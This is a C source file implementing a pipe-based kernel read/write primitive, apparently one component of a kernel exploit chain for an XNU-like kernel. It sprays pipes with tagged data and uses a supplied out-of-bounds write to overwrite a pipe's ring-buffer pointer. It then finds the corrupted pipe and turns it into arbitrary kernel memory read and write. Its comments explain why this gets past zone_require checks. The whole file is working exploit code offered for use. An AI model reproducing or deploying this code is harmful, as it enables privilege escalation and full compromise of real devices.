/* Krw.c — pipe ring-buffer hijack.
 *
 * Why pipes: the ring a pipe reads from is a plain kalloc data buffer, not a
 * kalloc_type object, so it lives in the generic size-class zones beside
 * other variable-size allocations. zone_require guards typed objects at free
 * time; a corrupted pipe is only ever read or written through read(2) and
 * write(2), which do not re-validate the ring pointer.
 */
#include "Krw.h"

#include <errno.h>
#include <fcntl.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define MAX_CHUNK 0x1000

extern void eng_install_krw(struct krw *k);   /* Engine.c */

static int write_all(int fd, const void *buf, size_t n) {
    const uint8_t *p = buf;
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w <= 0) return -1;
        off += (size_t)w;
    }
    return 0;
}

static int read_all(int fd, void *buf, size_t n) {
    uint8_t *p = buf;
    size_t off = 0;
    while (off < n) {
        ssize_t r = read(fd, p + off, n - off);
        if (r <= 0) return -1;
        off += (size_t)r;
    }
    return 0;
}

int krw_spray(struct krw_pipe *p, int n, size_t cap) {
    return krw_spray_tagged(p, n, cap, 0);
}

int krw_spray_tagged(struct krw_pipe *p, int n, size_t cap, uint32_t tag) {
    if (!p || n <= 0 || n > KRW_MAX_PIPES || cap < 8) return -1;
    memset(p, 0, sizeof *p);
    p->n = n;
    p->cap = cap;
    p->hit = -1;
    uint8_t *fill = malloc(cap);
    if (!fill) return -1;
    for (int i = 0; i < n; i++) {
        memset(fill, 0x5a, cap);
        memcpy(fill, &tag, 4);
        uint32_t idx = (uint32_t)i;
        memcpy(fill + 4, &idx, 4);
        p->fds[i][0] = p->fds[i][1] = -1;
        if (pipe(p->fds[i]) != 0) { free(fill); krw_release(p); return -1; }
        fcntl(p->fds[i][0], F_SETFL, O_NONBLOCK);   /* probing must not block */
        if (write_all(p->fds[i][1], fill, cap) != 0) {
            free(fill);
            krw_release(p);
            return -1;
        }
    }
    free(fill);
    return 0;
}

int krw_identify(const uint8_t *buf, size_t n, uint32_t tag) {
    if (!buf || n < 8) return -1;
    uint32_t got = 0, idx = 0;
    memcpy(&got, buf, 4);
    if (got != tag) return -1;
    memcpy(&idx, buf + 4, 4);
    return (int)idx;
}

void krw_release(struct krw_pipe *p) {
    if (!p) return;
    for (int i = 0; i < p->n; i++) {
        if (p->fds[i][0] >= 0) close(p->fds[i][0]);
        if (p->fds[i][1] >= 0) close(p->fds[i][1]);
        p->fds[i][0] = p->fds[i][1] = -1;
    }
    p->n = 0;
    p->hit = -1;
}

void krw_bind_oob(struct krw_pipe *p, krw_oob_fn fn, void *ctx) {
    if (!p) return;
    p->oob = fn;
    p->oob_ctx = ctx;
}

static void build_payload(struct krw_pipe_fields *f, uint64_t addr, size_t len) {
    memset(f, 0, sizeof *f);
    f->cnt = (uint32_t)len;
    f->size = (uint32_t)len;
    f->buffer = addr;
    f->rpos = 0;
    f->wpos = 0;
}

static bool fire(struct krw_pipe *p, uint64_t addr, size_t len) {
    if (!p || !p->oob) return false;
    struct krw_pipe_fields f;
    build_payload(&f, addr, len);
    return p->oob(p->oob_ctx, &f, sizeof f);
}

/* Only the corrupted pipe serves the target; every other pipe still returns
 * its 0x5a fill, so a matching 8-byte prefix identifies the hit uniquely.
 * Nothing is written back — the read consumes, and each arm resets rpos. */
static int find_hit(struct krw_pipe *p, uint64_t expect) {
    for (int i = 0; i < p->n; i++) {
        uint8_t buf[8];
        ssize_t r = read(p->fds[i][0], buf, sizeof buf);
        if (r < 8) continue;
        uint64_t got = 0;
        memcpy(&got, buf, 8);
        if (got == expect) return i;
    }
    return -1;
}

bool krw_probe(struct krw_pipe *p, uint64_t addr, uint64_t expect) {
    if (!p || !p->oob || expect == 0) return false;
    if (!fire(p, addr, 8)) return false;
    p->hit = find_hit(p, expect);
    return p->hit >= 0;
}

bool krw_read(struct krw_pipe *p, uint64_t addr, void *buf, size_t n) {
    if (!p || !buf || n == 0 || n > MAX_CHUNK || p->hit < 0) return false;
    if (!fire(p, addr, n)) return false;
    return read_all(p->fds[p->hit][0], buf, n) == 0;
}

bool krw_write(struct krw_pipe *p, uint64_t addr, const void *buf, size_t n) {
    if (!p || !buf || n == 0 || n > MAX_CHUNK || p->hit < 0) return false;
    if (!fire(p, addr, n)) return false;
    return write_all(p->fds[p->hit][1], buf, n) == 0;
}

/* ------------------------------------------------------------- vtable bind */
static struct krw_pipe *g_pipe;

static bool vread(void *ctx, uint64_t a, void *b, size_t n) {
    return krw_read((struct krw_pipe *)ctx, a, b, n);
}

static bool vwrite(void *ctx, uint64_t a, const void *b, size_t n) {
    return krw_write((struct krw_pipe *)ctx, a, b, n);
}

void krw_install(struct krw_pipe *p) {
    if (!p) return;
    g_pipe = p;
    struct krw k = { vread, vwrite, p };
    eng_install_krw(&k);
}

int eng_krw_probe(uint64_t addr, uint64_t expect) {
    return krw_probe(g_pipe, addr, expect) ? 0 : -1;
}
